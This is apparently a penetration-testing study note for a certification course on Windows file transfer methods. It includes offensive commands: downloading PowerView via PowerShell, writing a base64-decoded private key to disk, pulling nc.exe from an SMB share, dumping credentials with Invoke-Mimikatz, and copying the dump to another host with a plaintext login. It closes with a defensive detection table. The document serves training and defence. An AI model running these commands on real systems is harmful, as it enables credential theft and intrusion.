```markdown
---
tags:
  - cpts
  - penetration-testing
  - windows-file-transfer-methods
date: "{{DATE}}"
status: complete
difficulty: intermediate
---

# Windows File Transfer Methods

> **🎯 Objective:** Understand various file transfer methods in Windows and their implications for both attackers and defenders.

---

## 📋 Overview

The Windows operating system provides multiple utilities for file transfer operations. Understanding these methods can help both attackers to operate stealthily and defenders to monitor and mitigate threats effectively.

**Key Concepts:**
- PowerShell
- Base64 Encoding & Decoding
- HTTP/HTTPS File Transfer
- SMB Protocol
- FTP Protocol
- WebDAV

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sS -p 80,443,21,445 <target_ip>
```

### Service-Specific Enumeration
```bash
nmap --script smb-enum-shares.nse -p 445 <target_ip>
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Outbound HTTP/HTTPS allowed | Potential for file transfer using PowerShell Web Downloads | High |
| SMB Protocol Enabled | Potential for file transfer via SMB | Medium |
| FTP Server Running | Potential for file transfer via FTP | Low |

### Misconfiguration Checklist
- [ ] Outbound HTTP/HTTPS traffic is unrestricted
- [ ] SMB protocol is enabled and accessible
- [ ] FTP server is running with write access

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: PowerShell Web Downloads
```powershell
(New-Object Net.WebClient).DownloadFile('https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/dev/Recon/PowerView.ps1','C:\Users\Public\Downloads\PowerView.ps1')
```

### Attack Vector 2: Base64 Encoding & Decoding
```powershell
[IO.File]::WriteAllBytes("C:\Users\Public\id_rsa", [Convert]::FromBase64String("<base64_encoded_string>"))
```

### Attack Vector 3: SMB File Transfer
```cmd
copy \\192.168.220.133\share\nc.exe C:\Users\Public\
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```powershell
Invoke-Mimikatz -DumpCreds | Out-File C:\Users\Public\dumps.txt
```

### Persistence & Lateral Movement
```cmd
net use \\192.168.49.128\c$ /user:john johnpassword
copy C:\Users\Public\dumps.txt \\192.168.49.128\c$\dumps.txt
```

---

## 🗺️ Exam Mental Model

```text
Windows File Transfer Methods
  ├── PowerShell Web Downloads
  │   ├── DownloadFile Method
  │   └── DownloadString Method (fileless)
  ├── Base64 Encoding & Decoding
  ├── SMB Protocol
  ├── FTP Protocol
  └── WebDAV
```

> [!SUCCESS] Rule of Thumb for Windows File Transfer Methods
> Always verify file integrity with hash comparisons and consider "fileless" methods that execute directly in memory.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| PowerShell Web Downloads | Monitor HTTP/HTTPS traffic for suspicious downloads | Restrict outbound HTTP/HTTPS traffic to trusted domains |
| Base64 Encoding & Decoding | Detect base64 encoded strings in network traffic | Implement strict file integrity checks and monitor for unexpected changes |
| SMB Protocol | Monitor SMB traffic for unauthorized access attempts | Disable or restrict SMB protocol usage |
| FTP Protocol | Monitor FTP traffic for unauthorized uploads/downloads | Restrict FTP server access to trusted users |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. PowerShell is the most versatile tool for file transfers on Windows.
> 2. Base64 encoding is useful for small files and bypassing restrictions.
> 3. SMB protocol is fast but often blocked by firewalls.
> 4. HTTP/HTTPS methods are most likely to work due to firewall policies.
> 5. WebDAV provides SMB-like functionality over HTTP.
> 6. FTP is reliable but may require firewall configuration.
> 7. Always verify file integrity with hash comparisons.
> 8. Consider "fileless" methods that execute directly in memory.

---

## 🔗 Related Topics

- [[Windows PowerShell]]
- [[SMB Protocol]]
- [[File Transfer Protocols]]

---

## 🧪 Practice

- [ ] HTB Room: Windows File Transfer
- [ ] CTF Challenge: File Transfer Reconnaissance
- [ ] Reproduce exploit manually without tools
```